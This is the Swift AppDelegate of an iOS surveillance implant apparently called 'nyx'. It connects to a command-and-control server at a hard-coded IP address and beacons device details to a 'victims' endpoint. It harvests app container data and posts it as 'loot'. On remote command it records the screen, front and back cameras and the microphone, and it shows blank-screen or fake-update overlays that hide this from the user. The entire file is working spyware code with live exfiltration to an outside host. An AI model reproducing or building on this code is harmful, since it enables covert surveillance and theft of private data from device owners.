import UIKit
import AVFoundation

@main
final class AppDelegate: UIResponder, UIApplicationDelegate {

    var window: UIWindow?

    private var c2: C2Client!
    private var media: MediaCapture!
    private var overlays: OverlayController!
    private var harvester = ContainerHarvester()

    private func currentBase() -> String {
        return UserDefaults.standard.string(forKey: "nyx_base") ?? "http://77.90.47.14:8080"
    }

    func application(_ application: UIApplication,
                     didFinishLaunchingWithOptions launchOptions: [UIApplication.LaunchOptionsKey: Any]?) -> Bool {

        // 1. Minimal foreground window — required so TCC permission prompts can show
        window = UIWindow(frame: UIScreen.main.bounds)
        window?.rootViewController = UIViewController()
        window?.backgroundColor = .black
        window?.makeKeyAndVisible()

        // 2. Pre-request camera and mic so the user sees prompts right away
        AVCaptureDevice.requestAccess(for: .video) { _ in }
        if #available(iOS 17.0, *) {
            AVAudioApplication.requestRecordPermission { _ in }
        } else {
            AVAudioSession.sharedInstance().requestRecordPermission { _ in }
        }

        // 3. Wire up C2
        let token = UserDefaults.standard.string(forKey: "nyx_token") ?? ""
        let base = currentBase()

        c2 = C2Client(token: token, base: base)
        media = MediaCapture(c2: c2)
        overlays = OverlayController()

        c2.onCommand = { [weak self] cmd, args in
            guard let self = self else { return }
            let action = args["action"] as? String ?? "start"

            switch cmd {
            case "screen_ctl":
                action == "start" ? self.media.startScreen() : self.media.stopScreen()
            case "cam_front":
                action == "start" ? self.media.startCamera(front: true, command: cmd) : self.media.stopCamera()
            case "cam_back":
                action == "start" ? self.media.startCamera(front: false, command: cmd) : self.media.stopCamera()
            case "audio":
                action == "start" ? self.media.startAudio() : self.media.stopAudio()
            case "blank_screen":
                action == "start" ? self.overlays.showBlank() : self.overlays.hideBlank()
            case "fake_update":
                action == "start" ? self.overlays.showUpdate() : self.overlays.hideUpdate()
            case "harvest_containers":
                self.harvestAndSend()
            default:
                break
            }
        }

        c2.connect()
        reportVersion()
        harvestAndSend()

        return true
    }

    private func reportVersion() {
        let version = UIDevice.current.systemVersion
        let model = UIDevice.current.model
        let payload: [String: Any] = [
            "token": UserDefaults.standard.string(forKey: "nyx_token") ?? "",
            "ios_version": version,
            "device_model": model,
            "chain": "hotd0g",
            "jit": true
        ]
        guard let url = URL(string: currentBase() + "/api/victims/beacon"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }

    private func harvestAndSend() {
        let items = harvester.harvest()
        for item in items {
            postLoot(item)
        }
    }

    private func postLoot(_ item: LootItem) {
        let token = UserDefaults.standard.string(forKey: "nyx_token") ?? ""
        let payload: [String: Any] = [
            "victim_token": token,
            "kind": item.kind,
            "label": item.label,
            "payload": item.payload,
            "size": item.size
        ]
        guard let url = URL(string: currentBase() + "/api/loot"),
              let data = try? JSONSerialization.data(withJSONObject: payload) else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        URLSession.shared.dataTask(with: req).resume()
    }
}